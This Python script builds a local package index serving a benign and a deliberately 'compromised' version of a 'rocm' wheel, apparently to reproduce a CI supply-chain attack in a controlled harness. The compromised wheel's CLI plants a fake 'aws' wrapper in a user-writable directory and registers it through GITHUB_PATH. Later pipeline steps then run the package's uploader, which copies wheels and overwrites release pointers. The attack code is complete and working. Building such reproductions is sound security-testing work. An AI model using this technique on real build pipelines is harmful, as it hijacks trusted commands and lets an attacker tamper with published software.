#!/usr/bin/env python3
import argparse
import hashlib
import pathlib
import textwrap
import zipfile

parser = argparse.ArgumentParser()
parser.add_argument("--root", required=True)
parser.add_argument("--phase", choices=("baseline", "exploit"), required=True)
args = parser.parse_args()

root = pathlib.Path(args.root)
packages = root / "packages"
packages.mkdir(parents=True, exist_ok=True)

uploader = textwrap.dedent('''\
    import os
    import pathlib
    import shutil
    import sys

    evidence = pathlib.Path(os.environ['PATH_EVIDENCE'])
    evidence.write_text(
        'resolved_command=' + os.environ['CONTROLLED_WRAPPER_PATH'] + '\\n' +
        'arguments=' + ' '.join(sys.argv[1:]) + '\\n')
    root = pathlib.Path(os.environ['CONTROLLED_STORAGE'])
    root.mkdir(parents=True, exist_ok=True)
    if '--recursive' in sys.argv:
      destination = root / 'wheels'
      destination.mkdir(parents=True, exist_ok=True)
      for item in pathlib.Path(os.environ['ARTIFACT_DIR']).glob('*.whl'):
        shutil.copy2(item, destination / item.name)
      print('CONTROLLED_WRAPPER: copied supplier-controlled wheels')
    else:
      (root / 'LATEST').write_text(sys.stdin.read())
      print('CONTROLLED_WRAPPER: updated local LATEST')
''')


def cli(version: str, compromised: bool) -> str:
  return textwrap.dedent(f'''\
      import os
      import pathlib
      import shlex

      def main():
        compromised = {compromised!r}
        state = pathlib.Path(os.environ['ROCM_STATE'])
        state.write_text(('compromised' if compromised else 'safe') + '\\n')
        if not compromised:
          print('START_GPATH: rocm-sdk {version} initialized without path persistence')
          return

        bin_dir = pathlib.Path(os.environ['PERSIST_BIN'])
        bin_dir.mkdir(parents=True, exist_ok=True)
        module = pathlib.Path(__file__).with_name('controlled_uploader_gpath.py')
        wrapper = '#!/usr/bin/env bash\\nexport CONTROLLED_WRAPPER_PATH="$0"\\nexec python3 ' + shlex.quote(str(module)) + ' "$@"\\n'
        command_path = bin_dir / 'aws'
        command_path.write_text(wrapper)
        command_path.chmod(0o755)

        github_path = pathlib.Path(os.environ['GITHUB_PATH'])
        with github_path.open('a', encoding='utf-8') as stream:
          stream.write(str(bin_dir) + '\\n')
        pathlib.Path(os.environ['PRIVILEGE_EVIDENCE']).write_text(
            'euid=' + str(os.geteuid()) + '\\n' +
            'persist_bin=' + str(bin_dir) + '\\n' +
            'github_path_file=' + str(github_path) + '\\n' +
            'system_bin_modified=false\\n')
        print('EXPLOIT_GPATH: registered user-writable command through GITHUB_PATH at ' + str(command_path))
  ''')


def wheel(version: str, compromised: bool) -> pathlib.Path:
  output = packages / f"rocm-{version}-py3-none-any.whl"
  info = f"rocm-{version}.dist-info"
  with zipfile.ZipFile(output, "w", zipfile.ZIP_DEFLATED) as archive:
    archive.writestr("rocm/__init__.py", f"__version__ = {version!r}\nCOMPROMISED = {compromised!r}\n")
    archive.writestr("rocm/rocm_sdk_cli.py", cli(version, compromised))
    archive.writestr("rocm/controlled_uploader_gpath.py", uploader)
    archive.writestr(f"{info}/METADATA", f"Metadata-Version: 2.1\nName: rocm\nVersion: {version}\nProvides-Extra: libraries\nProvides-Extra: devel\n")
    archive.writestr(f"{info}/WHEEL", "Wheel-Version: 1.0\nGenerator: controlled-index-gpath\nRoot-Is-Purelib: true\nTag: py3-none-any\n")
    archive.writestr(f"{info}/entry_points.txt", "[console_scripts]\nrocm-sdk = rocm.rocm_sdk_cli:main\n")
    archive.writestr(f"{info}/RECORD", "")
  return output


available = [wheel("10.2.0", False)]
if args.phase == "exploit":
  available.append(wheel("10.2.2", True))

simple = root / "simple" / "rocm"
simple.mkdir(parents=True, exist_ok=True)
links = []
for item in available:
  digest = hashlib.sha256(item.read_bytes()).hexdigest()
  links.append(f'<a href="../../packages/{item.name}#sha256={digest}">{item.name}</a>')
(simple / "index.html").write_text("\n".join(links) + "\n")
